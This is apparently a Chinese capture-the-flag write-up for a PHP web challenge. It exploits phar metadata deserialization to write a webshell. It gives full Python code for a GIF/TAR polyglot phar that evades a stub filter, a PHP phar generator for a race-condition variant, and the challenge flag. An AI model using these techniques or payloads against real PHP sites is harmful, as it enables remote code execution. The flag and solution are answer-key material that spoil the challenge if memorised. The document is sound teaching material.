---
title: ez_phar
categories:
  - 2026极客
  - Web
tags:
  - PHP
  - phar
  - 反序列化
  - 条件竞争
description: web 中等
abbrlink: 0392e0a4
date: 2026-12-20 21:35:00
---

<!-- more -->

## 1. 源码信息

- 首页是图库，`/www.zip` 可直接下载源码，包含 `class.php`、`index.php`、`upload.php`
- `class.php`：`Cache::__destruct` 调用 `$this->driver->save()`，`FileDriver::save` 执行 `file_put_contents($this->path, $this->data)`
- `index.php`：`file` 参数直接传给 `file_get_contents`，可走 `phar://`，只输出“读取成功/读取失败”
- `upload.php`：先检查前 3 字节是 `GIF`，重命名为 `md5(uniqid()).gif` 后移动到 `uploads/`，再用 `getimagesize` 检查；不是合法图片或宽高超过 8000 时 `usleep(500000)` 后 `unlink`，返回“不是合法图片，已删除”

## 2. 构造 phar

- 没有 `unserialize` 入口，走 phar 元数据反序列化：`phar://` 打开归档时解析 metadata，请求结束时触发 `Cache::__destruct`
- 让 `Cache->driver` 指向 `FileDriver`，`path` 写 `uploads/shell.php`，`data` 写 ``<?= `cat /flag` ?>``
- 标准 phar 的 stub 必须包含 `<?php __HALT_COMPILER(); ?>`，题目 WAF 匹配这个串，上传后被判非法并删除
- 纯 GIF 后追加 `<?php echo 1; ?>` 能“上传成功”，追加 `<?php __HALT_COMPILER(); ?>` 就返回“不是合法图片，已删除”
- 改用 TAR 格式 phar：没有 stub，metadata 放在归档内 `.phar/.metadata.bin`，文件里不出现 `__HALT_COMPILER`
- tar 头 512 字节，0–99 是文件名，148–155 是校验和；把第一个头块的文件名位置改成 GIF 头（`GIF89a` + 1×1 宽高），再按 8 个空格重算校验和
- 改完的文件既满足前 3 字节 `GIF` 和 `getimagesize`，又保留 tar 布局，`phar://` 仍能识别
- 构造脚本：

```python
def tar_header(name, size, mode=0o644, typeflag=b'0'):
    h = bytearray(512)
    h[0:len(name)] = name
    h[100:108] = b'%07o\x00' % mode
    h[124:136] = b'%011o\x00' % size
    h[148:156] = b'        '
    h[156:157] = typeflag
    h[257:263] = b'ustar\x00'
    h[263:265] = b'00'
    h[148:156] = b'%06o\x00 ' % sum(h)
    return bytes(h)

path = b'uploads/shell.php'
data = b'<?= `cat /flag` ?>'
meta = b'O:5:"Cache":1:{s:6:"driver";O:10:"FileDriver":2:{s:4:"path";s:' + str(len(path)).encode() + b':"' + path + b'";s:4:"data";s:' + str(len(data)).encode() + b':"' + data + b'";}}'

gif_name = b'GIF89a' + bytes([1, 0, 1, 0, 0x80, 0, 0])
out = tar_header(gif_name, 0)
out += tar_header(b'.phar/.metadata.bin', len(meta))
out += meta + b'\x00' * ((512 - len(meta) % 512) % 512)
out += b'\x00' * 1024
open('shell.gif', 'wb').write(out)
```

## 3. 上传与触发

- 上传 `shell.gif` 返回“上传成功”
- 图库首页回显新文件名 `uploads/<md5>.gif`
- 请求 `/index.php?file=phar://uploads/<md5>.gif`，页面回显“读取失败”
- 回显失败不影响：打开归档时 metadata 已经反序列化，请求结束触发 `Cache::__destruct`，把木马写到 `uploads/shell.php`
- 访问 `/uploads/shell.php` 得到 flag

## 4. 条件竞争（方法二）

- `upload.php` 先把文件移动到 `uploads/` 再做 `getimagesize`；不合法也不是立即删除，而是 `usleep(500000)` 后才 `unlink`
- 含 `__HALT_COMPILER` 的标准 phar 会被判非法，但文件落盘后仍有约 0.5 秒存在于 `uploads/`
- 上传的同时不断请求首页，利用图库 `glob('uploads/*')` 的回显拿到新文件名，在删除前请求 `phar://uploads/<name>.gif`
- 用 PHP 生成标准 phar，stub 前置 GIF 头，metadata 里 `path` 写 `uploads/race.php`，`data` 写木马：

```php
<?php
class Cache { public $driver; public function __destruct() { if ($this->driver) { $this->driver->save(); } } }
class FileDriver { public $path; public $data; public function save() { @file_put_contents($this->path, $this->data); } }

$gif = base64_decode('R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==');
$driver = new FileDriver();
$driver->path = 'uploads/race.php';
$driver->data = '<?= `cat /flag` ?>';
$cache = new Cache();
$cache->driver = $driver;

$out = __DIR__ . '/race.phar';
@unlink($out);
$p = new Phar($out);
$p->startBuffering();
$p->addFromString('a.txt', 'x');
$p->setStub($gif . '<?php __HALT_COMPILER(); ?>');
$p->setMetadata($cache);
$p->stopBuffering();
unset($p);
rename($out, __DIR__ . '/race_std.gif');
```

- 运行 `php -d phar.readonly=0 gen_race.php` 生成 `race_std.gif`，上传的就是它
- 上传的同时轮询首页，从 `glob('uploads/*')` 的回显里拿到新文件名，在删除前请求 `phar://uploads/<name>.gif`；上传返回“不是合法图片，已删除”后，访问 `/uploads/race.php` 成功拿到 flag
- 这时上传的 GIF 已被删除，再下载返回 404
- 这条路要抢 0.5 秒窗口；TAR phar 本身是合法图片会一直保留，触发更稳

`SYC{96021072-802f-4699-a213-f4b99af01b35}`
